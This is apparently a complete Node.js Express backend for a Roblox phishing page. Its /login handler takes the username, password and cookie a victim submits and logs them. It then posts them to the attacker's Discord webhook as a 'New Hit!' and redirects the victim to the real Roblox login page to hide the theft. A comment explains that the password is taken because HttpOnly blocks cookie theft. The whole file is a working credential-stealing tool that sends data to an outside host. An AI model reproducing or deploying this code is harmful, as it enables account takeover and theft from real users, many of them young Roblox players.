  const express = require('express');
const app = express();
const fetch = require('node-fetch');
const path = require('path');

// PASTE YOUR DISCORD WEBHOOK URL HERE
const WEBHOOK_URL = "YOUR_WEBHOOK_URL_HERE";

app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

app.post('/login', async (req, res) => {
  const cookie = req.body.cookie || "No Cookie Found";
  const username = req.body.username || "Unknown";
  const password = req.body.password || "Unknown"; // Capturing password since HttpOnly blocks cookies

  console.log(`Captured: ${username} | Pass: ${password} | Cookie: ${cookie}`);

  if (WEBHOOK_URL !== "YOUR_WEBHOOK_URL_HERE") {
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: `**New Hit!**\n**User:** ${username}\n**Pass:** ${password}\n**Cookie:** \`${cookie}\``
      })
    });
  }

  res.redirect('https://www.roblox.com/login');
});

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const listener = app.listen(process.env.PORT || 3000, () => {
  console.log('Your app is listening on port ' + listener.address().port);
});
